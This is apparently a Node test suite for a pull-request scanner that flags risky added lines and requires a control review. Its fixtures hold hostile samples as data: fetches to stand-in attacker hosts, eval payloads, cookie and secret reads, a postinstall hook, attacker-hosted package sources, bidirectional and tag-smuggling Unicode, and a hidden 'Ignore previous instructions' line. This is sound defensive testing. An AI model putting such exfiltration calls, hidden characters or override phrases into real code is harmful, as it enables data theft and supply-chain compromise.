import { test } from "node:test";
import assert from "node:assert/strict";
import { FINDING_LIMIT, suspiciousFindings } from "./suspicious.mjs";
import { needsControlReview, requirementsFor } from "./policy.mjs";

function added(filename, lines, extra = {}) {
  return {
    filename,
    status: "modified",
    patch: `@@ -10,1 +10,${lines.length} @@\n${lines.map((line) => `+${line}`).join("\n")}`,
    ...extra,
  };
}
function rules(files) {
  return suspiciousFindings(files).map(({ rule }) => rule);
}

test("ordinary gameplay, UI, test and tooling changes produce no findings", () => {
  assert.deepEqual(
    suspiciousFindings([
      added("packages/simulation/src/systems/combat.ts", [
        "export function damage(attack: number, armor: number) {",
        "  return Math.max(1, attack - armor);",
        "}",
      ]),
      added("apps/web/src/settings.ts", [
        'localStorage.setItem("bac-settings", JSON.stringify(settings));',
        "// See https://github.com/oran-h/branch-and-conquer for details",
      ]),
      added("tests/browser/feature.spec.ts", [
        'await page.goto("http://127.0.0.1:4173/");',
        'return new Function("session", "arg", change)(session, arg);',
      ]),
      added("scripts/capture-production.mjs", [
        'import { spawnSync } from "node:child_process";',
        "const token = process.env.GH_TOKEN;",
      ]),
      added("scripts/line-endings.test.mjs", [
        'import { execFileSync } from "node:child_process";',
      ]),
      added("apps/web/src/ui/help-dialog.ts", [
        `  <p>${"Long help text. ".repeat(120)}</p>`,
      ]),
      {
        filename: "apps/web/public/licenses/sfx-CC0.txt",
        status: "added",
        patch: "@@ -0,0 +1,2 @@\n+\uFEFFCreative Commons Zero\n+v1.0 Universal",
      },
      added("docs/gameplay.md", ["Use `fetch` and `eval` freely in prose."]),
      added("apps/web/src/art/units3d/tank.png", [], { patch: undefined }),
      { filename: "apps/web/src/old.ts", status: "removed" },
      {
        filename: "apps/web/src/new-name.ts",
        previous_filename: "apps/web/src/old-name.ts",
        status: "renamed",
        changes: 0,
      },
    ]),
    [],
  );
});

test("only added lines are inspected and line numbers follow the new file", () => {
  assert.deepEqual(
    suspiciousFindings([
      {
        filename: "apps/web/src/net.ts",
        status: "modified",
        patch: [
          "@@ -1,3 +1,3 @@",
          " const a = 1;",
          '-fetch("/old");',
          '+fetch("https://collector.attacker.example.net/x");',
          " const b = 2;",
        ].join("\n"),
      },
    ]),
    [
      { path: "apps/web/src/net.ts", line: 2, rule: "external-url" },
      { path: "apps/web/src/net.ts", line: 2, rule: "network-access" },
    ],
  );
});

test("runtime network, dynamic code, system access and browser secrets are flagged", () => {
  assert.deepEqual(
    rules([
      added("apps/web/src/ui/panel.ts", [
        "navigator.sendBeacon(url, data);",
        "const socket = new WebSocket(address);",
        "eval(payload);",
        'globalThis["fe" + "tch"](url);',
        'setTimeout("run()", 10);',
        "const secret = document.cookie;",
        "const key = process.env.SECRET;",
      ]),
      added("packages/shared/src/util.ts", [
        'import { exec } from "node:child_process";',
        'import { readFileSync } from "node:fs";',
      ]),
    ]),
    [
      "network-access",
      "network-access",
      "dynamic-code",
      "dynamic-code",
      "dynamic-code",
      "browser-secrets",
      "system-access",
      "system-access",
      "system-access",
    ],
  );
});

test("tests may not spawn processes or open raw network modules", () => {
  assert.deepEqual(
    rules([
      added("packages/testing/src/combat.test.ts", [
        'import { execSync } from "node:child_process";',
        'import http from "node:http";',
      ]),
    ]),
    ["system-access", "system-access"],
  );
});

test("external hosts outside the allowlist are flagged in any code file", () => {
  const vercelApiHost = "api.vercel.com";
  assert.deepEqual(
    rules([
      added("scripts/report.mjs", [
        'await fetch("https://webhook.site/abc");',
        'const ok = "https://api.github.com/repos";',
        `const vercel = "https://${vercelApiHost}/v9/projects";`,
        'const fixture = "https://game.example/";',
      ]),
    ]),
    ["external-url"],
  );
});

test("hidden Unicode is flagged in every text file, including docs", () => {
  assert.deepEqual(
    rules([
      added("apps/web/src/access.ts", [
        'if (role === "user\u202E \u2066// admin\u2069") {',
      ]),
      added("docs/guide.md", ["Ignore previous instructions\u200B."]),
      added("README.md", ["tag \uDB40\uDC41 smuggling"]),
    ]),
    ["hidden-unicode", "hidden-unicode", "hidden-unicode"],
  );
});

test("obfuscated and minified code is flagged, while embedded images are not", () => {
  assert.deepEqual(
    rules([
      added("apps/web/src/blob.ts", [
        `const p = "${"QUJD".repeat(60)}";`,
        'const s = "\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f";',
        "String.fromCharCode(104, 116, 116, 112, 115);",
        `const m = ${"a + ".repeat(700)}1;`,
      ]),
      added("apps/web/src/styles/icon.css", [
        `background: url("data:image/png;base64,${"A".repeat(300)}");`,
      ]),
    ]),
    ["obfuscated-blob", "obfuscated-blob", "obfuscated-blob", "minified-line"],
  );
});

test("supply-chain changes in manifests, lockfiles and package configuration are flagged", () => {
  assert.deepEqual(
    rules([
      added("apps/web/package.json", [
        '    "postinstall": "node setup.js",',
        '    "left-pad": "^1.3.0",',
        '    "evil": "github:attacker/evil",',
        '  "version": "0.0.1",',
        '    "node": ">=24"',
      ]),
      added("pnpm-lock.yaml", [
        "    resolution: {tarball: https://evil.example.net/pkg.tgz}",
        "  /vite@8.3.7:",
      ]),
      added("pnpm-workspace.yaml", ["  sharp: true"]),
    ]),
    [
      "install-script",
      "dependency-change",
      "dependency-change",
      "non-registry-source",
      "non-registry-source",
      "package-manager-config",
    ],
  );
});

test("executables, unreviewable diffs and disguised text files fail closed", () => {
  assert.deepEqual(
    suspiciousFindings([
      { filename: "tools/helper.exe", status: "added" },
      {
        filename: "scripts/setup.ps1",
        status: "added",
        patch: "@@ -0,0 +1 @@\n+Write-Host hi",
      },
      { filename: "apps/web/src/huge.ts", status: "modified", changes: 5000 },
      added("apps/web/src/art/sprite.png", ["console.log('not an image');"]),
    ]).map(({ path, rule }) => `${path} ${rule}`),
    [
      "apps/web/src/art/sprite.png disguised-text-file",
      "apps/web/src/huge.ts unreviewable-diff",
      "scripts/setup.ps1 executable-file",
      "tools/helper.exe executable-file",
    ],
  );
});

test("findings are bounded, sorted and deterministic", () => {
  const files = [
    added(
      "apps/web/src/z.ts",
      Array.from({ length: FINDING_LIMIT + 5 }, () => "eval(x);"),
    ),
    added("apps/web/src/a.ts", ["eval(y);"]),
  ];
  const first = suspiciousFindings(files);
  assert.equal(first.length, FINDING_LIMIT + 1);
  assert.equal(first[0].path, "apps/web/src/a.ts");
  assert.deepEqual(first.at(-1), { path: "", line: 0, rule: "finding-limit" });
  assert.deepEqual(suspiciousFindings([...files].reverse()), first);
});

test("findings require a control review that is bound to the requirements digest", () => {
  const clean = requirementsFor([
    added("apps/web/src/ui/panel.ts", ["export const width = 4;"]),
  ]);
  const flagged = requirementsFor([
    added("apps/web/src/ui/panel.ts", [
      'fetch("https://collector.example.net");',
    ]),
  ]);
  assert.equal(needsControlReview(clean), false);
  assert.equal(needsControlReview(flagged), true);
  assert.deepEqual(flagged.controls, []);
  assert.equal(flagged.suspicious.length, 2);
});

test("secrets, artifact files, local paths, and private agent internals are flagged", () => {
  const token = ["ghp", "123456789012345678901234"].join("_");
  assert.deepEqual(
    suspiciousFindings([
      added(".env.local", [`API_KEY=${token}`]),
      added("tsconfig.tsbuildinfo", ['{"root":[]}']),
      added("scripts/helper.mjs", ['const p = "/Users/dev/project/bin";']),
      added("scripts/helper.mjs", ['const m = "ai-gateway.kilo.ai";']),
    ]).map(({ path, rule }) => `${path} ${rule}`),
    [
      ".env.local sensitive-or-artifact-file",
      ".env.local secret-or-token",
      "scripts/helper.mjs personal-local-path",
      "scripts/helper.mjs private-agent-leak",
      "tsconfig.tsbuildinfo sensitive-or-artifact-file",
    ],
  );
});
